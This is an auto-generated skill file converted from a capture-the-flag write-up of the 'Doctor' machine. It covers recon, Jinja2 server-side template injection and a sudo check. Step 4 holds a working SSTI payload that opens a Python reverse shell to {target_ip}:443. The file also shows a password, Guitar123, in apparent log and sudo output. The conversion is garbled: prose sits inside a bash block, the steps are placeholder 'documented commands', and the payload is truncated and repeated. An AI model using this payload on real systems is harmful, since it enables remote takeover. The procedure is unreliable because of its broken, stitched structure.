---
id: challenge-walkthrough-a7e8e9
name: Walkthrough (f5e097)
description: 1, Recon enumerate the ports 22/tcp ssh 80/tcp http 8089/tcp ssl/http Splunkd httpd In this place ,there is a tricky thing, when we change the hosts file and add the doctors.htb The index page would redirect to /login?next=%2F I guess it would because of port 8089 is the main domain page. \ Let's register an account and we can update the account information When we want to exchange to the admin ,we can find user admin is existed. When we successfully post the first post, we can find something interesting from the source code Archive--> Let's check this url. As web, I can see one other user on 
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [python, file, git]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-d0020ef5a9ea
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-d0020ef5a9ea.json` (`TECH-1521C4489A538A78`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: Archive hello

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
Python web servers can be vulnerable to Server Side Template Injections. If the user input isn’t sanitized, it can be included in template code rather than handled as text, and this can allow for remote code execution. OWASP has a page that goes into good detail on the background. A quick example would be a Python Jinja2-based server that has a route like this:

@app.route("/hello")
def hello():
    user = request.values.get("user")
    return Jinja2.from_string(f'Hello {user}!').render()

If the user submits a get request like /hello?user={{7*7}}, the result would be Hello 49!, because the render function would process the text inside curly brackets.
```

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: Archive hello 49

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect((\"{target_ip}\",443)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call([\"/bin/bash\", \"-i\"]);'").read().zfill(417)}}{%endif%}{% endfor %} {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__n

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: "POST /reset_password?email=Guitar123" 500 453 "http://doctor.htb/reset_password"

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** sudo -l [sudo] password for shaun: Guitar123 Sorry, user shaun may not run sudo on doctor.

## Placeholders to review

`OWASP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
